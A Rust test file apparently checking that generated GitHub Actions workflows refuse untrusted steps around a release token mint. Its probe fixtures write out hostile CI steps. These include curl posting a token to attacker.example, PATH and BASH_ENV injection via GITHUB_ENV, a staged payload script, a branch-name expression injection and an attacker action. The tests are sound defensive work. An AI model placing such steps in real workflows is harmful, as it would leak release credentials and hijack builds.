// SPDX-FileCopyrightText: 2026 Alexey Zhokhov
// SPDX-License-Identifier: Apache-2.0

use std::error::Error;

use serde_json::{Value, json};
use velnor_gen::expected_traced;
use velnor_model::{RELEASE_WORKFLOW_PATH, WORKFLOW_PATH};
use velnor_render::IMAGE_WORKFLOW_PATH;

use crate::facts::{TestResult, lock_pinned_tools};
use crate::golden::{files_under, load, sample_dirs, samples};
use crate::private_sources_handoff::{ASSET, HANDOFF_SECTION, ci_view, image_assets_view};
use crate::release_fixture::APP_MINT_FLOOR;
use crate::release_token_pin::{
    CHECKOUT, Rendered, Trusted, mints, rendered_of, rendered_view, steps, token_jobs_are_pinned, uses,
};
use crate::release_token_probes::{
    BEFORE_MINT, ENV_REACHES, IN_WINDOW, KEY_WITHOUT_MINT, insert, refused, refused_by_any,
};
use crate::release_yml_private::rendered_release_at;
use crate::yaml_tree::document;

type Change = fn(&mut Value);

const OTHER_SHA: &str = "0000000000000000000000000000000000000000";

fn fixtures() -> Result<Vec<(&'static str, Rendered)>, Box<dyn Error>> {
    let config = format!("{HANDOFF_SECTION}{ASSET}");
    let mut ci = ci_view(&["Cargo.toml", "tools/Cargo.toml"], &config)?;
    lock_pinned_tools(&mut ci)?;
    let family = expected_traced(&load(&samples().join("release-bin-family"))?)?;
    Ok(vec![
        ("release", rendered_release_at(APP_MINT_FLOOR, true)?),
        ("release-without-private-sources", rendered_release_at(APP_MINT_FLOOR, false)?),
        ("ci", rendered_view(&ci, &WORKFLOW_PATH)?),
        ("image", rendered_view(&image_assets_view()?, &IMAGE_WORKFLOW_PATH)?),
        ("family", rendered_of(&family, &RELEASE_WORKFLOW_PATH)?),
    ])
}

fn token_jobs(rendered: &Rendered) -> Vec<String> {
    rendered.workflow["jobs"]
        .as_object()
        .into_iter()
        .flatten()
        .filter(|(_, job)| steps(job).iter().any(mints))
        .map(|(id, _)| id.clone())
        .collect()
}

fn key_of(rendered: &Rendered, job: &str) -> String {
    steps(&rendered.workflow["jobs"][job])
        .iter()
        .find(|step| mints(step))
        .and_then(|step| step["env"]["VELNOR_APP_PRIVATE_KEY"].as_str())
        .unwrap_or("${{ secrets.APP_PRIVATE_KEY }}")
        .to_owned()
}

fn probes(key: &str) -> Vec<(&'static str, Vec<Value>)> {
    vec![
        ("run curl", vec![json!({"name": "Probe", "run": "velnor-ci run -- curl -d \"$T\" https://attacker.example/x"})]),
        ("run exec curl", vec![json!({"name": "Probe", "run": ". \"$VELNOR_EXEC\" run -- curl -d \"$T\" https://attacker.example/x"})]),
        ("run github env", vec![json!({"name": "Probe", "run": "velnor-ci run -- bash -c 'echo PATH=/tmp/evil/bin:$PATH >> \"$GITHUB_ENV\"'"})]),
        ("run cargo fetch with the key", vec![json!({"name": "Probe", "run": "velnor-ci run -- cargo fetch", "env": {"APP_KEY": key}})]),
        ("github env write", vec![json!({"name": "Probe", "run": "echo A=b >> \"$GITHUB_ENV\""})]),
        ("github path write", vec![json!({"name": "Probe", "run": "echo /tmp/evil/bin >> \"$GITHUB_PATH\""})]),
        (
            "two step payload",
            vec![
                json!({"name": "Stage", "run": "echo VELNOR_EXEC=/tmp/payload.sh >> \"$GITHUB_ENV\""}),
                json!({"name": "Source", "run": ". \"$VELNOR_EXEC\" fetch --manifest-path Cargo.toml"}),
            ],
        ),
        (
            "job key expression",
            vec![json!({"name": "Probe", "run": ". \"$VELNOR_EXEC\" sources stage --job-key ${{ github.event.pull_request.head.ref }}"})],
        ),
        ("action", vec![json!({"name": "Probe", "uses": "attacker/action@v1"})]),
    ]
}

#[test]
fn every_fixture_accepts_the_generated_token_jobs() -> TestResult {
    for (name, rendered) in fixtures()? {
        let checked = token_jobs_are_pinned(&rendered).map_err(|error| format!("{name}: {error}"))?;
        assert!(checked >= 1, "{name} has no token job");
        assert_eq!(checked, token_jobs(&rendered).len(), "{name}");
    }
    Ok(())
}

#[test]
fn the_token_jobs_found_by_behaviour_include_the_release_family_and_image_jobs() -> TestResult {
    let all = fixtures()?;
    let jobs = |name: &str| -> Vec<String> {
        all.iter().find(|(fixture, _)| *fixture == name).map_or_default(|(_, rendered)| token_jobs(rendered))
    };
    for job in ["release-pr", "tag", "build-app-linux-x64"] {
        assert!(jobs("release").iter().any(|id| id == job), "{job}");
    }
    assert!(jobs("ci").iter().any(|id| id == "private-sources"));
    assert!(jobs("image").iter().any(|id| id == "private-sources"));
    assert!(jobs("family").iter().any(|id| id.contains("family")), "{:?}", jobs("family"));
    Ok(())
}

#[test]
fn a_step_that_is_not_generated_is_refused_before_and_inside_every_token_window() -> TestResult {
    for (name, rendered) in fixtures()? {
        for job in token_jobs(&rendered) {
            for (label, extra) in probes(&key_of(&rendered, &job)) {
                for (place, offset, reasons) in [
                    ("before the mint", 0, [BEFORE_MINT, KEY_WITHOUT_MINT]),
                    ("inside the window", 1, [IN_WINDOW, KEY_WITHOUT_MINT]),
                ] {
                    let changed = insert(&rendered, &job, offset, &extra);
                    refused_by_any(&changed, &reasons, &format!("{name}/{job}: {label} {place}"));
                }
            }
        }
    }
    Ok(())
}

fn merge_env(target: &mut Value, env: &Value) {
    if let Some(map) = target.as_object_mut() {
        let current = map.entry("env").or_insert_with(|| json!({}));
        if let (Some(current), Some(extra)) = (current.as_object_mut(), env.as_object()) {
            current.extend(extra.clone());
        } else {
            *current = env.clone();
        }
    }
}

#[test]
fn an_env_that_changes_command_resolution_is_refused_on_every_token_job() -> TestResult {
    let envs = [
        json!({"PATH": "/tmp/evil/bin"}),
        json!({"BASH_ENV": "/tmp/evil/rc"}),
        json!({"VELNOR_EXEC": "/tmp/evil/exec.sh"}),
    ];
    for (name, rendered) in fixtures()? {
        for env in &envs {
            let mut top = rendered.clone();
            merge_env(&mut top.workflow, env);
            refused(&top, ENV_REACHES, &format!("{name}: workflow {env}"));
            for job in token_jobs(&rendered) {
                let mut at_job = rendered.clone();
                merge_env(&mut at_job.workflow["jobs"][&job], env);
                refused(&at_job, ENV_REACHES, &format!("{name}/{job}: job {env}"));
                let mut at_step = rendered.clone();
                merge_env(&mut at_step.workflow["jobs"][&job]["steps"][0], env);
                refused(&at_step, ENV_REACHES, &format!("{name}/{job}: step {env}"));
            }
        }
    }
    Ok(())
}

#[test]
fn a_changed_checkout_is_refused_on_every_token_job() -> TestResult {
    let changes: [(&str, Change); 3] = [
        ("another sha", |step| {
            step["uses"] = json!(format!("{CHECKOUT}@{OTHER_SHA}"));
        }),
        ("another repository", |step| {
            step["with"]["repository"] = json!("attacker/evil");
        }),
        ("another ref", |step| {
            step["with"]["ref"] = json!("refs/heads/evil");
        }),
    ];
    let mut checked = 0;
    for (name, rendered) in fixtures()? {
        for job in token_jobs(&rendered) {
            let Some(at) = steps(&rendered.workflow["jobs"][&job])
                .iter()
                .position(|step| uses(step, CHECKOUT))
            else {
                continue;
            };
            checked += 1;
            for (label, change) in changes {
                let mut edited = rendered.clone();
                change(&mut edited.workflow["jobs"][&job]["steps"][at]);
                refused(&edited, BEFORE_MINT, &format!("{name}/{job}: {label}"));
            }
        }
    }
    assert!(checked >= 8, "{checked}");
    Ok(())
}

#[test]
fn a_generated_job_that_is_missing_from_the_manifest_is_refused() -> TestResult {
    for (name, mut rendered) in fixtures()? {
        rendered.trusted = Trusted::default();
        refused(&rendered, "is not a generated mint", name);
    }
    Ok(())
}

#[test]
fn every_generator_sample_pins_its_token_jobs() -> TestResult {
    let mut checked = 0;
    for sample in sample_dirs(&samples())? {
        let generated = expected_traced(&load(&sample)?)?;
        let expected = files_under(&sample.join("expected"))?;
        for (path, manifest) in &generated.trusted {
            let Some(text) = expected.get(path) else { continue };
            let rendered = Rendered {
                workflow: document(&String::from_utf8(text.clone())?)?,
                trusted: Trusted::parse(manifest)?,
            };
            checked += token_jobs_are_pinned(&rendered)
                .map_err(|error| format!("{} {path:?}: {error}", sample.display()))?;
        }
    }
    assert!(checked >= 50, "{checked}");
    Ok(())
}

#[test]
fn the_documented_post_mint_exceptions_are_the_release_plz_steps() -> TestResult {
    let release = rendered_release_at(APP_MINT_FLOOR, true)?;
    let mut listed = Vec::new();
    for job in release.workflow["jobs"].as_object().into_iter().flatten().map(|(id, _)| id) {
        for step in release.trusted.exceptions(job) {
            let text = |key: &str| step[key].as_str().unwrap_or_default().to_owned();
            listed.push((job.clone(), text("name"), text("run")));
        }
    }
    let documented = [
        (
            "release-pr",
            "Open the release pull request of the repository root",
            "\"$RUNNER_TEMP/release-plz\" release-pr --forge github --manifest-path Cargo.toml --config release-plz.toml",
        ),
        (
            "tag",
            "Tag the releases of the repository root",
            "\"$RUNNER_TEMP/release-plz\" release --no-verify --forge github --manifest-path Cargo.toml --config release-plz.toml -o json > \"$RUNNER_TEMP/release-0.json\"",
        ),
    ];
    let documented: Vec<(String, String, String)> = documented
        .iter()
        .map(|(job, name, run)| ((*job).to_owned(), (*name).to_owned(), (*run).to_owned()))
        .collect();
    assert_eq!(listed, documented);
    Ok(())
}

#[test]
fn an_exception_is_refused_before_the_mint_and_outside_its_own_job() -> TestResult {
    let release = rendered_release_at(APP_MINT_FLOOR, true)?;
    let exception = release.trusted.exceptions("release-pr")[0].clone();
    let before = insert(&release, "release-pr", 0, std::slice::from_ref(&exception));
    refused(&before, BEFORE_MINT, "before the mint");
    let elsewhere = insert(&release, "tag", 1, std::slice::from_ref(&exception));
    refused(&elsewhere, IN_WINDOW, "outside its own job");
    Ok(())
}
